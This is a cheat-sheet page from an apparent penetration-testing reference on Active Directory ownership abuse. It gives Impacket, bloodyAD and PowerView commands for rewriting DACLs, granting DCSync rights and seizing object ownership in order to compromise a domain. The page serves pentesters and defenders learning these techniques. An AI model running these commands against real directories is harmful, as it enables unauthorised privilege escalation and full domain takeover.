---
title: Ownership Abuse
description: Abuse or modify object ownership
categories: [Active Directory, Privilege Escalation]
tags: [Active Directory, Privilege Escalation, Lateral Movement, ACL Abuse]
weight: 2
---


## WriteDACL
By default, the owner of an object is implicitly granted access to modify the DACL of the owned object (`WriteDACL`). If we control the owner object, we may leverage this to give ourselves full control access (aka `GenericAll`) over the owned object.

If a controlled object has `WriteDACL` over a domain object, we can grant it `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` access rights so that it may be leveraged for **DCSync** to completely compromise the domain.

> NOTE: If an account is not the owner but has `WriteDACL` access over the object nonetheless, the abuse documented below still works.

### Linux Perspective
We can use `dacledit.py` from Impacket to give our owner object full control access over the object it owns.
```bash
dacledit.py -action 'write' -rights 'FullControl' -principal $OWNER -target $OWNED \
$DOMAIN/$USER:$PASS
```

To give the owner object of a domain the access rights to DCSync, we may use the command below:
```bash
dacledit.py -action 'write' -rights 'DCSync' -principal $OWNER -target $OWNED \
$DOMAIN/$USER:$PASS
```

Alternatively, we may bloodyAD to achieve the same.
```bash
bloodyAD --host $DC_HOST -d $DOMAIN -u $USER -p $PASS add genericAll $OWNED $OWNER
```
```bash
bloodyAD --host $DC_HOST -d $DOMAIN -u $USER -p $PASS add dcsync $OWNED $OWNER
```

### Windows Perspective
The PowerView function `Add-DomainObjectAcl` may be used to modify the DACL of an owned object from a domain-joined Windows machine under the context
```Powershell
Add-DomainObjectAcl -TargetIdentity $Owned -PrincipalIdentity $Owner -Rights All
```
Alternatively, we may also create a PSCredential object and give it during the function call.
```Powershell
$SecPassword = ConvertTo-SecureString "$PASS" -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential("$DOMAIN\$OWNER", $SecPassword)

Add-DomainObjectAcl -Credential $Cred -TargetIdentity $Owned -PrincipalIdentity $Owner -Rights All
```

## Modify Ownership
If we have `WriteOwner` over a user account, we can take ownership as the principal exercising that right, then modify the DACL to grant access.
> NOTE: An `OWNER RIGHTS` ACE can restrict an owner's implicit DACL-write access, so ownership alone does not guarantee full control.

### Linux Perspective
We use `owneredit.py` from Impacket to change the ownership of the user to an account we control.
```bash
owneredit.py -action write -new-owner $NEW_OWNER -target $TARGET $DOMAIN/$USER:$PASS
```

### Windows Perspective
The PowerView function `Set-DomainObjectOwner` may be used to change the ownership of a user object from a domain-joined Windows machine. It must be run from a process in the context of the user who has access to modify ownership information over the target user, or we can supply a PSCredential object instead.
```powershell
$SecPassword = ConvertTo-SecureString "$PASS" -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential("$DOMAIN\$USER", $SecPassword)
Set-DomainObjectOwner -Credential $Cred -TargetIdentity $TARGET -OwnerIdentity $OWNER
```
